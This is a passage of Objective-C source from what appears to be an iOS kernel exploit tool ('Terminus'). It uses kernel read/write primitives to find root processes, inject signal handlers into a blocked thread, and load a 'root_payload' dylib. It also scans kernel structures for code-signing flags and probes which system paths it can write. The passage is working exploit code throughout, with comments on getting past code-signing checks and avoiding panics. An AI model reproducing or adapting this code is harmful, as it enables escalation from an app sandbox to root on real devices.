        for (unsigned procIndex = 0; procIndex < gRSProcCount; ++procIndex) {
            RSProcEntry *entry = &gRSProcs[procIndex];
            if (entry->pid > 1 &&
                strcmp(entry->name, kRSRootCandidates[index]) == 0) {
                return entry;
            }
        }
    }
    return NULL;
}

static BOOL RSVerifyProcIdentity(const RSProcEntry *entry)
{
    uint64_t pidWord = 0;
    if (!RSRead64(entry->proc + kRSProcPid, &pidWord, @"target pid") ||
        (uint32_t)pidWord != entry->pid) {
        return NO;
    }
    char name[17] = {0};
    RSReadProcName(entry->proc, name);
    if (strcmp(name, entry->name) != 0) return NO;

    uint64_t rawRo = 0, rawUcred = 0, uidWord = 0;
    if (!RSRead64(entry->proc + kRSProcRo, &rawRo, @"target ro") ||
        !RSRead64(RSKernelPtr(rawRo) + kRSProcRoUcred, &rawUcred,
                  @"target ucred") ||
        !RSRead64(RSKernelPtr(rawUcred) + 0x18, &uidWord,
                  @"target uid")) {
        return NO;
    }
    return (uint32_t)uidWord == entry->uid &&
        (uint32_t)(uidWord >> 32) == entry->euid;
}

typedef struct {
    uint64_t uthread;
    uint64_t thread;
    uint64_t savedState;
    uint64_t neonState;
    RSSavedState64 state;
    int signal;
    uint32_t bit;
    uint64_t pathAddress;
    uint64_t pathStorage;
    uint64_t sigactAddress;
    uint64_t trampAddress;
    uint64_t originalSigact;
    uint64_t originalTramp;
    uint32_t originalSiglist;
    uint32_t originalThreadSigmask;
    BOOL clearThreadMask;
    uint8_t originalPathRegion[88];
    uint8_t originalExecArgvRegion[16];
    uint8_t originalExecPtrRegion[16];
    int execArgvSlot;
    uint64_t execArgvPointer;
    uint64_t execArgvStorage;
    uint8_t originalNeonRegion[88];
    NSString *symbolName;
} RSTargetThread;

enum {
    kRSMaxInjectThreads = 8,
    kRSMaxScanThreads = 32,
};

static BOOL RSThreadStateIsBlocked(uint32_t threadState)
{
    return (threadState & kRSThreadStateWait) != 0 &&
        (threadState & (kRSThreadStateRun | kRSThreadStateWaking)) == 0;
}

/* Verify that the selected thread is still asleep in the same syscall with
 * the same saved PC/SP and the same saved-state/NEON buffers we armed.  The
 * kernel builds the signal frame from the live saved SP, so injecting after
 * the thread woke would make ps_sigact point at a stale user address. */
static BOOL RSTargetThreadStillArmed(const RSTargetThread *t, NSString *label)
{
    uint32_t threadState = 0;
    if (!RSRead32(t->thread + kRSThreadState, &threadState, label)) {
        return NO;
    }
    if (!RSThreadStateIsBlocked(threadState)) {
        RSSetError([NSString stringWithFormat:
            @"%@: target thread state=0x%x is not blocked",
            label, threadState]);
        return NO;
    }
    uint64_t rawSaved = 0, rawNeon = 0;
    if (!RSRead64(t->thread + kRSThreadMachineUserState, &rawSaved, label) ||
        !RSRead64(t->thread + kRSThreadMachineUserState + 0x10,
                  &rawNeon, label)) {
        return NO;
    }
    if (RSKernelPtr(rawSaved) != t->savedState ||
        RSKernelPtr(rawNeon) != t->neonState) {
        RSSetError([NSString stringWithFormat:
            @"%@: saved/neon pointers changed saved=0x%llx neon=0x%llx",
            label, RSKernelPtr(rawSaved), RSKernelPtr(rawNeon)]);
        return NO;
    }
    RSSavedState64 now = {0};
    if (!RSReadBytes(t->savedState, &now, sizeof(now), label)) {
        return NO;
    }
    if (now.pc != t->state.pc || now.sp != t->state.sp) {
        RSSetError([NSString stringWithFormat:
            @"%@: saved pc/sp changed pc=0x%llx sp=0x%llx",
            label, now.pc, now.sp]);
        return NO;
    }
    return YES;
}

static const int kRSInjectedSignals[] = {
    SIGUSR1, SIGUSR2, SIGWINCH, SIGINFO, SIGXCPU, SIGXFSZ, SIGVTALRM, SIGPROF,
    SIGPIPE, SIGTRAP, SIGILL, SIGFPE, SIGBUS, SIGSEGV, SIGSYS, SIGEMT,
};

static BOOL RSSymbolLooksBlocked(NSString *symbol)
{
    if (!symbol || symbol.length == 0 || [symbol isEqualToString:@"?"]) {
        return NO;
    }
    static NSString *const keys[] = {
        @"mach_msg", @"semwait", @"ulock", @"kevent", @"poll",
        @"select", @"recv", @"read", @"wait", @"sleep", @"pause",
        @"sigsuspend", @"workq", @"msg", @"lock",
    };
    for (size_t index = 0; index < sizeof(keys) / sizeof(keys[0]); ++index) {
        if ([symbol rangeOfString:keys[index]].location != NSNotFound) {
            return YES;
        }
    }
    return NO;
}

/* A live target uthread must still be linked into proc->p_uthlist. The
 * process main thread is the first entry inserted with TAILQ_INSERT_TAIL,
 * so checking membership (and the saved pc/sp snapshot) rejects a thread
 * that exited or was replaced while we were preparing signal state. */
static BOOL RSUthreadInProcList(uint64_t proc, uint64_t targetUthread,
                                NSString *label)
{
    uint64_t firstRaw = 0;
    if (!RSRead64(proc + kRSProcUthlist, &firstRaw, label)) return NO;
    uint64_t first = RSKernelPtr(firstRaw);
    if (!RSIsKernelPtr(first)) return NO;
    uint64_t uthread = first;
    for (unsigned index = 0; index < kRSMaxScanThreads; ++index) {
        if (uthread == targetUthread) return YES;
        uint64_t nextRaw = 0;
        if (!RSRead64(uthread + kRSUthreadList, &nextRaw, label)) return NO;
        uint64_t next = RSKernelPtr(nextRaw);
        if (!next || next == first) break;
        uthread = next;
    }
    return NO;
}

static BOOL RSTargetStillLive(uint64_t proc, const RSTargetThread *target,
                              NSString *label)
{
    if (!target || !RSIsKernelPtr(proc) || !RSIsKernelPtr(target->uthread)) {
        return NO;
    }
    if (!RSUthreadInProcList(proc, target->uthread, label)) return NO;
    uint64_t pcNow = 0, spNow = 0;
    if (!RSRead64(target->savedState + offsetof(RSSavedState64, pc),
                  &pcNow, label) ||
        !RSRead64(target->savedState + offsetof(RSSavedState64, sp),
                  &spNow, label)) {
        return NO;
    }
    return pcNow == target->state.pc && spNow == target->state.sp;
}

static NSString *RSPrepareRootPayload(NSString *normalized,
                                         krw_log_block_t logger)
{
    NSString *temporaryDirectory =
        [normalized stringByAppendingPathComponent:@"tmp"];
    NSError *directoryError = nil;
    if (![NSFileManager.defaultManager
            createDirectoryAtPath:temporaryDirectory
      withIntermediateDirectories:YES
                       attributes:nil
                            error:&directoryError]) {
        RSSetError([NSString stringWithFormat:
            @"could not create temp directory: %@",
            directoryError.localizedDescription ?: @"unknown"]);
        return nil;
    }

    NSString *sourcePath = [NSBundle.mainBundle
        pathForResource:@"root_payload" ofType:@"dylib"];
    if (!sourcePath) {
        char executable[PATH_MAX] = {0};
        uint32_t executableSize = sizeof(executable);
        if (_NSGetExecutablePath(executable, &executableSize) == 0) {
            NSString *bundleDirectory =
                [NSString stringWithUTF8String:executable]
                    .stringByDeletingLastPathComponent;
            sourcePath = [bundleDirectory
                stringByAppendingPathComponent:@"root_payload.dylib"];
        }
    }
    NSData *sourceData = sourcePath ?
        [NSData dataWithContentsOfFile:sourcePath
                              options:NSDataReadingMappedIfSafe
                                error:nil] : nil;
    if (sourceData.length == 0) {
        RSSetError([NSString stringWithFormat:
            @"could not read root payload dylib at %@", sourcePath]);
        return nil;
    }
    NSMutableData *payloadData = [NSMutableData dataWithData:sourceData];
    static const char containerMarker[] = "@TERMINUS_CONTAINER@";
    NSRange markerRange = [payloadData rangeOfData:
        [NSData dataWithBytes:containerMarker
                       length:sizeof(containerMarker) - 1]
        options:0 range:NSMakeRange(0, payloadData.length)];
    const char *containerCString = normalized.fileSystemRepresentation;
    size_t containerLength = containerCString ? strlen(containerCString) : 0;
    if (markerRange.location == NSNotFound) {
        RSSetError(@"root payload dylib is missing its container marker");
        RSLog(logger,
            @"PAYLOAD_PATCH missing marker container_len=%zu container=%@",
            containerLength, normalized);
        return nil;
    }
    /* Do not patch the signed Mach-O on disk: changing even __DATA bytes
     * invalidates its code signature, and AMFI rejects the dlopen. The
     * payload derives its container from dladdr() when the marker is left
     * untouched. */
    RSLog(logger,
        @"PAYLOAD_PATCH skipped=preserve_codesign marker=0x%llx container=%@",
        (unsigned long long)markerRange.location, normalized);

    // Prefer the shortest path: it minimizes the number of saved-state
    // registers that must be written.  Paths up to 79 bytes (including NUL)
    // avoid x[28], which is the register at the end of the 88-byte window and
    // has been observed to race/time out during observed bulk writes.
    NSArray<NSString *> *candidates = @[
        @"/tmp/l",
        @"/private/var/tmp/l",
        [normalized stringByAppendingPathComponent:@"x"],
        [temporaryDirectory stringByAppendingPathComponent:@"pwnlib"],
    ];
    NSString *lastError = @"no payload path candidate";
    for (NSString *candidate in candidates) {
        const char *payloadCString = candidate.fileSystemRepresentation;
        size_t payloadLength = payloadCString ? strlen(payloadCString) : 0;
        if (!payloadCString || payloadLength == 0 ||
            payloadLength + 1 > 88) {
            lastError = [NSString stringWithFormat:
                @"root payload path length %zu exceeds 88-byte register region: %@",
                payloadLength, candidate];
            RSLog(logger, @"PAYLOAD_CANDIDATE path=%@ len=%zu ok=0", candidate, payloadLength);
            continue;
        }
        unlink(payloadCString);
        BOOL wrote = [payloadData writeToFile:candidate atomically:NO];
        int chmodResult = wrote ? chmod(payloadCString, 0755) : -1;
        RSLog(logger, @"PAYLOAD_CANDIDATE path=%@ len=%zu write=%d chmod=%d",
              candidate, payloadLength, wrote, chmodResult);
        if (wrote && chmodResult == 0) {
            return candidate;
        }
        lastError = [NSString stringWithFormat:
            @"could not write/chmod root payload dylib at %@", candidate];
    }
    RSSetError(lastError);
    return nil;
}

static BOOL RSSignalFreeInProc(uint64_t proc, int signal,
                               uint32_t originalCatch,
                               uint32_t originalSiginfo,
                               uint64_t *sigactOut, uint64_t *trampOut)
{
    uint32_t bit = UINT32_C(1) << (signal - 1);
    uint64_t actAddress = proc + kRSProcSigacts + (uint64_t)signal * 8ULL;
    uint64_t trampAddress = proc + kRSProcSigacts +
        kRSSigactsTramp + (uint64_t)signal * 8ULL;
    uint64_t act = 0, tramp = 0;
    if (!RSRead64(actAddress, &act, @"candidate ps_sigact") ||
        !RSRead64(trampAddress, &tramp, @"candidate ps_trampact")) {
        return NO;
    }
    if (sigactOut) *sigactOut = act;
    if (trampOut) *trampOut = tramp;
    return (originalCatch & bit) == 0 && (originalSiginfo & bit) == 0 &&
        act == 0 && tramp == 0;
}

static void RSProbeTaskThreads(krw_log_block_t logger, uint64_t proc,
                                uint64_t uthread, unsigned index)
{
    uint64_t rawRo = 0, ro = 0, rawPrProc = 0, rawPrTask = 0;
    uint64_t task = 0;
    if (RSRead64(proc + kRSProcRo, &rawRo, @"probe proc_ro")) {
        ro = RSKernelPtr(rawRo);
        if (RSIsKernelPtr(ro)) {
            RSRead64(ro, &rawPrProc, @"proc_ro pr_proc");
            RSRead64(ro + 8, &rawPrTask, @"proc_ro pr_task");
            task = RSKernelPtr(rawPrTask);
        }
    }
    RSLog(logger,
        @"TASKPROBE_PROCRO index=%u proc=0x%016llx raw_ro=0x%016llx ro=0x%016llx raw_pr_proc=0x%016llx raw_pr_task=0x%016llx task=0x%016llx",
        index, proc, rawRo, ro, rawPrProc, rawPrTask, task);
    if (index == 0) {
        uint64_t sigWords[6] = {0};
        for (size_t i = 0; i < 6; ++i) {
            RSRead64(proc + 0x190 + i * 8, &sigWords[i],
                     @"probe proc sigslot");
        }
        uint64_t roWords[8] = {0};
        if (RSIsKernelPtr(ro)) {
            for (size_t i = 0; i < 8; ++i) {
                RSRead64(ro + i * 8, &roWords[i], @"probe proc_ro word");
            }
        }
        RSLog(logger,
            @"PROBE_SIGSLOTS proc=0x%016llx w0=0x%016llx w1=0x%016llx w2=0x%016llx w3=0x%016llx w4=0x%016llx w5=0x%016llx",
            proc, sigWords[0], sigWords[1], sigWords[2], sigWords[3],
            sigWords[4], sigWords[5]);
        RSLog(logger,
            @"PROBE_PROCRO_WORDS ro=0x%016llx w0=0x%016llx w1=0x%016llx w2=0x%016llx w3=0x%016llx w4=0x%016llx w5=0x%016llx w6=0x%016llx w7=0x%016llx",
            ro, roWords[0], roWords[1], roWords[2], roWords[3],
            roWords[4], roWords[5], roWords[6], roWords[7]);
        /* Locate the proc code-signing flags field by scanning the proc,
         * proc_ro, and task objects for values known from crash reports:
         * notifyd=0x22002301, UserEventAgent=0x22003301, Terminus=0x22002305. */
        const uint32_t wantedFlags[] = {
            0x22002301U, 0x22003301U, 0x22002305U, 0x22000301U,
        };
        uint64_t scanBase[3] = {proc, ro, task};
        const char *scanName[3] = {"proc", "proc_ro", "task"};
        size_t scanLen[3] = {0xe00, 0x300, 0x800};
        for (int r = 0; r < 3; ++r) {
            if (!RSIsKernelPtr(scanBase[r])) continue;
            uint8_t *buf = calloc(1, scanLen[r]);
            if (!buf) continue;
            if (RSReadBytes(scanBase[r], buf, scanLen[r],
                            @"flag scan region")) {
                for (size_t off = 0; off + 4 <= scanLen[r]; off += 4) {
                    uint32_t v = 0;
                    memcpy(&v, buf + off, 4);
                    for (size_t wi = 0;
                         wi < sizeof(wantedFlags) / sizeof(wantedFlags[0]);
                         ++wi) {
                        if (v == wantedFlags[wi]) {
                            RSLog(logger,
                                @"FLAGSCAN region=%s base=0x%016llx off=0x%zx val=0x%08x",
                                scanName[r], scanBase[r], off, v);
                        }
                    }
                }
            } else {
                RSLog(logger, @"FLAGSCAN region=%s base=0x%016llx read_failed",
                      scanName[r], scanBase[r]);
            }
            free(buf);
        }
    }
    if (!RSIsKernelPtr(task)) {
        RSLog(logger, @"TASKPROBE index=%u no_task error=%@", index,
              gRSError ?: @"invalid task");
        return;
    }
    uint64_t map = 0, next = 0, prev = 0, countWord = 0;
    if (!RSRead64(task + 0x28, &map, @"task map") ||
        !RSRead64(task + 0x50, &next, @"task threads next") ||
        !RSRead64(task + 0x58, &prev, @"task threads prev") ||
        !RSRead64(task + 0x78, &countWord, @"task thread counts")) {
        RSLog(logger, @"TASKPROBE index=%u read_failed error=%@",
              index, gRSError ?: @"unknown");
        return;
    }
    RSLog(logger,
        @"TASKPROBE index=%u task=0x%016llx map=0x%016llx uthread=0x%016llx threads_next=0x%016llx threads_prev=0x%016llx counts=0x%016llx next_rel_uthread=-0x%llx",
        index, task, map, uthread, next, prev, countWord,
        (unsigned long long)(uthread - next));

    if (index == 0 && RSIsKernelPtr(next)) {
        uint64_t head[4] = {0};
        for (size_t i = 0; i < 4; ++i) {
            RSRead64(next + i * 8, &head[i], @"thread head field");
        }
        RSLog(logger,
            @"TASKPROBE_LINK task=0x%016llx next=0x%016llx head0=0x%016llx head1=0x%016llx head2=0x%016llx head3=0x%016llx",
            task, next, head[0], head[1], head[2], head[3]);
        uint64_t troRaw = 0;
        if (RSRead64(next + 0x418, &troRaw, @"thread t_tro")) {
            uint64_t ownerRaw = 0;
            BOOL ownerOK = RSRead64(RSKernelPtr(troRaw), &ownerRaw,
                                    @"thread_ro owner");
            RSLog(logger,
                @"TASKPROBE_TRO3 thread=0x%016llx tro_raw=0x%016llx tro=0x%016llx owner_raw=0x%016llx owner=0x%016llx ok=%d",
                next, troRaw, RSKernelPtr(troRaw), ownerRaw,
                RSKernelPtr(ownerRaw), ownerOK);
        }
        uint64_t words[6] = {0};
        for (size_t i = 0; i < 6; ++i) {
            RSRead64(next + 0x430 + i * 8, &words[i], @"thread tail");
        }
        RSLog(logger,
            @"TASKPROBE_TAIL thread=0x%016llx w430=0x%016llx w438=0x%016llx w440=0x%016llx w448=0x%016llx w450=0x%016llx w458=0x%016llx",
            next, words[0], words[1], words[2], words[3], words[4], words[5]);
    }

    uint64_t q[10] = {0};
    uint64_t base = uthread - 0x1d0;
    for (size_t i = 0; i < 10; ++i) {
        RSRead64(base + i * 8, &q[i], @"uthread-relative slot");
    }
    for (size_t i = 0; i < 10; ++i) {
        if (q[i] == 0) continue;
        RSLog(logger,
            @"TASKPROBE_SLOT index=%u rel_uthread=-0x%llx value=0x%016llx",
            index, (unsigned long long)(0x1d0 - i * 8), q[i]);
    }

    uint64_t contextData = 0;
    if (RSRead64(uthread - 0x4c8, &contextData,
                 @"contextData pointer")) {
        uint64_t canonical = RSKernelPtr(contextData);
        RSLog(logger,
            @"TASKPROBE_CONTEXT index=%u raw=0x%016llx canonical=0x%016llx",
            index, contextData, canonical);
        RSSavedState64 state = {0};
        if (RSIsKernelPtr(canonical) &&
            RSReadBytes(canonical, &state, sizeof(state),
                        @"contextData saved state")) {
            RSLog(logger,
                @"TASKPROBE_STATE index=%u flavor=0x%x pc=0x%016llx lr=0x%016llx sp=0x%016llx jophash=0x%016llx",
                index, state.flavor, state.pc, state.lr, state.sp,
                state.jophash);
        } else {
            RSLog(logger,
                @"TASKPROBE_STATE index=%u read_failed context=0x%016llx error=%@",
                index, canonical, gRSError ?: @"unknown");
        }
    } else {
        RSLog(logger,
            @"TASKPROBE_CONTEXT index=%u read_failed error=%@",
            index, gRSError ?: @"unknown");
    }

}

static void RSProbeThreadLayout(krw_log_block_t logger, uint64_t uthread,
                                 unsigned index)
{
    RSLog(logger,
        @"LAYOUT_BEGIN index=%u uthread=0x%016llx",
        index, uthread);
    uint64_t uthreadStart = uthread + 0xd0;
    uint8_t uthreadBytes[0x60] = {0};
    if (RSReadBytes(uthreadStart, uthreadBytes, sizeof(uthreadBytes),
                    @"uthread layout tail")) {
        for (size_t off = 0; off < sizeof(uthreadBytes); off += 8) {
            uint64_t value = 0;
            memcpy(&value, uthreadBytes + off, sizeof(value));
            RSLog(logger,
                @"LAYOUT_UTHREAD index=%u addr=0x%016llx rel=0x%llx value=0x%016llx",
                index, uthreadStart + off, 0xd0 + off, value);
        }
    } else {
        RSLog(logger, @"LAYOUT_UTHREAD index=%u read_failed error=%@",
              index, gRSError ?: @"unknown");
    }

    uint64_t threadWindowStart = uthread - 0x580ULL;
    uint8_t threadBytes[0x150] = {0};
    if (RSReadBytes(threadWindowStart, threadBytes, sizeof(threadBytes),
                    @"thread layout window")) {
        for (size_t off = 0; off < sizeof(threadBytes); off += 8) {
            uint64_t value = 0;
            memcpy(&value, threadBytes + off, sizeof(value));
            if (value == 0) continue;
            RSLog(logger,
                @"LAYOUT_THREAD index=%u addr=0x%016llx uthread_rel=-0x%llx value=0x%016llx",
                index, threadWindowStart + off,
                (unsigned long long)(uthread - (threadWindowStart + off)),
                value);
        }
    } else {
        RSLog(logger, @"LAYOUT_THREAD index=%u read_failed error=%@",
              index, gRSError ?: @"unknown");
    }
    RSLog(logger, @"LAYOUT_END index=%u uthread=0x%016llx",
          index, uthread);
}

static void RSLogEnvironmentProbe(krw_log_block_t logger)
{
    void *systemSym = dlsym(RTLD_DEFAULT, "system");
    void *posixSpawnSym = dlsym(RTLD_DEFAULT, "posix_spawn");
    void *openSym = dlsym(RTLD_DEFAULT, "open");
    void *creatSym = dlsym(RTLD_DEFAULT, "creat");
    void *chmodSym = dlsym(RTLD_DEFAULT, "chmod");
    void *chownSym = dlsym(RTLD_DEFAULT, "chown");
    void *notifySym = dlsym(RTLD_DEFAULT, "notify_post");
    RSLog(logger,
        @"ENV_SYMBOLS system=%p posix_spawn=%p open=%p creat=%p chmod=%p chown=%p notify_post=%p getuid=%p",
        systemSym, posixSpawnSym, openSym, creatSym, chmodSym, chownSym,
        notifySym, dlsym(RTLD_DEFAULT, "getuid"));
    const char *paths[] = {
        "/bin/sh", "/bin/ps", "/bin/ls", "/usr/bin/id",
        "/usr/bin/notifyutil", "/sbin/launchctl", "/bin/launchctl",
        "/usr/bin/true", "/usr/bin/false", "/var/mobile/Containers/Data/Application",
        "/private/var/tmp", "/var/tmp",
        "/private/var/tmp/terminus_root_proof",
        "/var/tmp/terminus_root_proof",
        "/private/var/.fseventsd", "/private/var/db/fseventsd",
        "/private/var/mobile/Library/Logs/CrashReporter",
        "/private/var/containers/Shared/SystemGroup",
    };
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); ++i) {
        struct stat st;
        memset(&st, 0, sizeof(st));
        int r = stat(paths[i], &st);
        RSLog(logger,
            @"ENV_PATH path=%s stat=%d errno=%d mode=%o uid=%u gid=%u size=%lld",
            paths[i], r, r ? errno : 0, (unsigned)st.st_mode,
            (unsigned)st.st_uid, (unsigned)st.st_gid,
            (long long)st.st_size);
    }
    const char *mounts[] = {"/", "/private/var", "/var/mobile/Containers/Data"};
    for (size_t i = 0; i < sizeof(mounts) / sizeof(mounts[0]); ++i) {
        struct statfs sf;
        memset(&sf, 0, sizeof(sf));
        int r = statfs(mounts[i], &sf);
        RSLog(logger,
            @"ENV_MOUNT path=%s statfs=%d errno=%d flags=0x%x fstype=%s",
            mounts[i], r, r ? errno : 0, r ? 0 : (unsigned)sf.f_flags,
            r ? "" : sf.f_fstypename);
    }
    NSArray<NSString *> *dirs = @[@"/bin", @"/usr/bin"];
    for (NSString *dir in dirs) {
        NSArray<NSString *> *entries =
            [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir
                                                               error:nil];
        entries = [entries sortedArrayUsingSelector:@selector(compare:)];
        NSMutableString *joined = [NSMutableString string];
        NSUInteger limit = MIN(entries.count, (NSUInteger)40);
        for (NSUInteger i = 0; i < limit; ++i) {
            if (i) [joined appendString:@","];
            [joined appendString:entries[i]];
        }
        RSLog(logger, @"ENV_DIR path=%@ count=%lu sample=%@",
              dir, (unsigned long)entries.count, joined);
    }
    const char *tmpDirs[] = {"/private/var/tmp", "/var/tmp"};
    for (size_t i = 0; i < sizeof(tmpDirs) / sizeof(tmpDirs[0]); ++i) {
        errno = 0;
        DIR *dirp = opendir(tmpDirs[i]);
        int opendirErrno = dirp ? 0 : errno;
        int count = 0;
        NSMutableString *names = [NSMutableString string];
        if (dirp) {
            struct dirent *ent = NULL;
            while ((ent = readdir(dirp)) != NULL && count < 12) {
                if (strcmp(ent->d_name, ".") == 0 ||
                    strcmp(ent->d_name, "..") == 0) continue;
                if (count) [names appendString:@","];
                [names appendString:[NSString stringWithUTF8String:ent->d_name]];
                ++count;
            }
            closedir(dirp);
        }
        RSLog(logger,
            @"ENV_TMPDIR path=%s opendir=%d errno=%d count=%d sample=%@",
            tmpDirs[i], dirp ? 0 : -1, opendirErrno, count, names);
    }
    NSArray<NSString *> *probePaths = @[
        @"/private/var/tmp/terminus_root_proof",
        @"/var/tmp/terminus_root_proof",
        @"/private/var/tmp/terminus_probe_read",
    ];
    for (NSString *probePath in probePaths) {
        const char *cpath = probePath.fileSystemRepresentation;
        struct stat st;
        memset(&st, 0, sizeof(st));
        errno = 0;
        int statResult = stat(cpath, &st);
        int statErrno = statResult ? errno : 0;
        errno = 0;
        int fd = open(cpath, O_RDONLY);
        int openErrno = fd >= 0 ? 0 : errno;
        char content[64] = {0};
        ssize_t amount = fd >= 0 ? read(fd, content, sizeof(content) - 1) : -1;
        if (fd >= 0) close(fd);
        RSLog(logger,
            @"ENV_PROBE_FILE path=%@ stat=%d stat_errno=%d mode=%o uid=%u gid=%u size=%lld open_ro=%d open_errno=%d read=%zd content=%s",
            probePath, statResult, statErrno, (unsigned)st.st_mode,
            (unsigned)st.st_uid, (unsigned)st.st_gid,
            (long long)st.st_size, fd, openErrno, amount,
            amount > 0 ? content : "");
    }
    NSArray<NSString *> *candidateDirs = @[
        @"/private/var/mobile/Library/Logs/CrashReporter",
        @"/private/var/mobile/Library/Logs",
        @"/private/var/mobile/Library",
        @"/private/var/mobile/Library/Caches",
        @"/private/var/mobile/Library/Preferences",
        @"/private/var/mobile/tmp",
        @"/private/var/mobile/Documents",
        @"/private/var/mobile/Media",
        @"/private/var/mobile/Media/DCIM",
        @"/private/var/containers/Shared/SystemGroup",
        @"/private/var/mobile/Containers/Data/Application",
    ];
    for (NSString *candidate in candidateDirs) {
        struct stat dst;
        memset(&dst, 0, sizeof(dst));
        errno = 0;
        int dirStat = stat(candidate.fileSystemRepresentation, &dst);
        int dirErrno = dirStat ? errno : 0;
        NSString *probeName = [candidate stringByAppendingPathComponent:
            [NSString stringWithFormat:@"terminus_app_probe_%d", (int)getpid()]];
        const char *probeC = probeName.fileSystemRepresentation;
        errno = 0;
        int createFD = open(probeC, O_CREAT | O_WRONLY | O_TRUNC, 0644);
        int createErrno = createFD >= 0 ? 0 : errno;
        ssize_t wrote = -1;
        int readFD = -1;
        int readErrno = 0;
        if (createFD >= 0) {
            wrote = write(createFD, "probe", 5);
            close(createFD);
            errno = 0;
            readFD = open(probeC, O_RDONLY);
            readErrno = readFD >= 0 ? 0 : errno;
            if (readFD >= 0) close(readFD);
            unlink(probeC);
        }
        DIR *candidateDir = opendir(candidate.fileSystemRepresentation);
        int candidateDirErrno = candidateDir ? 0 : errno;
        unsigned candidateEntryCount = 0;
        NSString *sampleName = @"";
        int sampleStatResult = -2;
        int sampleStatErrno = 0;
        int sampleOpenResult = -2;
        int sampleOpenErrno = 0;
        mode_t sampleMode = 0;
        uid_t sampleUid = 0;
        gid_t sampleGid = 0;
        if (candidateDir) {
            struct dirent *dirent = NULL;
            while ((dirent = readdir(candidateDir)) != NULL) {
                if (strcmp(dirent->d_name, ".") == 0 ||
                    strcmp(dirent->d_name, "..") == 0) continue;
                ++candidateEntryCount;
                if (sampleName.length == 0) {
                    sampleName = [NSString stringWithUTF8String:dirent->d_name]
                        ?: @"?";
                    NSString *samplePath = [candidate
                        stringByAppendingPathComponent:sampleName];
                    struct stat sampleStatus;
                    memset(&sampleStatus, 0, sizeof(sampleStatus));
                    errno = 0;
                    sampleStatResult = stat(samplePath.fileSystemRepresentation,
                        &sampleStatus);
                    sampleStatErrno = sampleStatResult ? errno : 0;
                    if (sampleStatResult == 0) {
                        sampleMode = sampleStatus.st_mode;
                        sampleUid = sampleStatus.st_uid;
                        sampleGid = sampleStatus.st_gid;
                    }
                    errno = 0;
                    sampleOpenResult = open(samplePath.fileSystemRepresentation,
                        O_RDONLY);
                    sampleOpenErrno = sampleOpenResult >= 0 ? 0 : errno;
                    if (sampleOpenResult >= 0) close(sampleOpenResult);
                }
                if (candidateEntryCount >= 5) break;
            }
            closedir(candidateDir);
        }
        RSLog(logger,
            @"ENV_CANDIDATE dir=%@ dir_stat=%d dir_errno=%d dir_mode=%o dir_uid=%u dir_gid=%u create=%d create_errno=%d wrote=%zd read=%d read_errno=%d opendir=%d opendir_errno=%d entries=%u sample=%@ sample_stat=%d sample_stat_errno=%d sample_mode=%o sample_uid=%u sample_gid=%u sample_open=%d sample_open_errno=%d",
            candidate, dirStat, dirErrno, (unsigned)dst.st_mode,
            (unsigned)dst.st_uid, (unsigned)dst.st_gid, createFD,
            createErrno, wrote, readFD, readErrno, candidateDir != NULL,
            candidateDirErrno, candidateEntryCount, sampleName,
            sampleStatResult, sampleStatErrno, (unsigned)sampleMode,
            (unsigned)sampleUid, (unsigned)sampleGid, sampleOpenResult,
            sampleOpenErrno);
    }
    char createPath[PATH_MAX] = {0};
    snprintf(createPath, sizeof(createPath),
        "/private/var/tmp/terminus_app_probe_%d", (int)getpid());
    errno = 0;
    int createFD = open(createPath, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    int createErrno = createFD >= 0 ? 0 : errno;
    struct stat createStat;
    memset(&createStat, 0, sizeof(createStat));
    int createStatResult = stat(createPath, &createStat);
    int createStatErrno = createStatResult ? errno : 0;
    if (createFD >= 0) close(createFD);
    if (createFD >= 0) unlink(createPath);
    RSLog(logger,
        @"ENV_TMP_CREATE path=%s open=%d errno=%d stat=%d stat_errno=%d uid=%u gid=%u",
        createPath, createFD, createErrno, createStatResult,
        createStatErrno, (unsigned)createStat.st_uid,
        (unsigned)createStat.st_gid);
}

BOOL krw_signal_root_run(krw_log_block_t logger, BOOL scanOnly)
{
    @autoreleasepool {
        gRSError = nil;
        gRSProcCount = 0;
        if (!krw_is_ready()) {
            RSLog(logger, @"FAIL reason=krw_not_ready");
            return NO;
        }
        KRWInfo info = krw_info();
        if (!(info.capabilities & KRWCapabilityArbitraryMappedRead) ||
            !(info.capabilities & KRWCapabilityArbitraryMappedWrite)) {
            RSLog(logger,
                @"FAIL reason=no_krw_caps primitive_read=%zu guard=%zu caps=0x%llx",
                info.primitiveReadSize, info.sourceGuardSize,
                info.capabilities);
            return NO;
        }

        int sessionStatus = krw_kread_bulk_session_begin();
        if (sessionStatus != KRWStatusOK) {
            RSLog(logger,
                @"FAIL reason=bulk_session_begin status=%d error=%@",
                sessionStatus, krw_last_error() ?: @"unknown");
            return NO;
        }
        gRSSelfTest = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-self"];
        BOOL directNotifyCall = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-call=notify"];
        BOOL rootNotifyCall = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-call=notify-root"];
        BOOL captureCall = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-call=capture"];
        BOOL execCall = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-call=exec"];
        BOOL creatCall = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-call=creat"];
        BOOL chdirCall = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-call=chdir"];
        BOOL creatInContainer = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-creat-container"];
        BOOL creatRelative = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-creat-relative"];
        BOOL creatRelativeShort = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-creat-r"];
        BOOL creatRelativeTmpR = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-creat-tmpr"];
        BOOL chdirContainer = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-chdir-container"];
        BOOL chdirTmp = [NSProcessInfo.processInfo.arguments
            containsObject:@"--signal-chdir-tmp"];
        if (captureCall) gRSSelfTest = YES;
        /* proc_ro is zone-checked by proc_get_ro(); pointing it at forged
         * memory panics. Keep disabled while we use direct shared-cache calls. */
        gRSForgeProcRo = NO;
        if ([NSProcessInfo.processInfo.arguments
                containsObject:@"--selftest-configd"]) {
            gRSConfigdWakeStarted = 1;
            pthread_t probeThread;
            pthread_attr_t probeAttributes;
            pthread_attr_init(&probeAttributes);
            pthread_attr_setdetachstate(&probeAttributes,
